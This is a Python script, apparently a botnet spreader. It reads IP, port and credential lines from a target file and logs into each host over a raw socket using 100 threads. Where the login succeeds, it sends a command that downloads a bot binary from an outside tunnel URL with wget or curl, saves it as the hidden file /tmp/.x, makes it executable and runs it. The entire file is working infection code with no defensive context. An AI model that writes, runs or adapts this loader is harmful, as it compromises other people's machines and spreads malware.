import socket, threading
from queue import Queue

BOT_URL = "http://mbgb95p9.free.tryportwarp.cc:14675/bot"
BOT_PATH = "/tmp/.x"
TIMEOUT = 5

def infect(target):
    try:
        parts = target.strip().split(":")
        if len(parts) < 2: return
        ip = parts[0].strip()
        port = int(parts[1].strip())
        user = parts[2].strip() if len(parts) > 2 else "root"
        pw = parts[3].strip() if len(parts) > 3 else ""

        s = socket.create_connection((ip, port), timeout=TIMEOUT)
        s.settimeout(TIMEOUT)
        
        try: banner = s.recv(1024).decode('utf-8', 'ignore').lower()
        except: banner = ""
        
        if "login" in banner or "user" in banner:
            s.sendall(f"{user}\n".encode()); s.recv(1024)
        
        s.sendall(f"{pw}\n".encode())
        resp = s.recv(1024).decode('utf-8', 'ignore').lower()
        
        if "incorrect" not in resp and "failed" not in resp:
            cmd = f"cd /tmp && wget -q {BOT_URL} -O {BOT_PATH} || curl -s {BOT_URL} -o {BOT_PATH}; chmod +x {BOT_PATH}; {BOT_PATH} &\n"
            s.sendall(cmd.encode())
            print(f"[+] Injected {ip}:{port} -> {user}:{pw}")
        s.close()
    except: pass

def worker(q):
    while True:
        target = q.get()
        if target is None: break
        infect(target)
        q.task_done()

if __name__ == "__main__":
    q = Queue()
    threads = [threading.Thread(target=worker, args=(q,), daemon=True) for _ in range(100)]
    for t in threads: t.start()
    
    with open("list_target.txt", "r") as f:
        for line in f:
            if line.strip() and not line.startswith("#"):
                q.put(line.strip())
    q.join()
    print("Done.")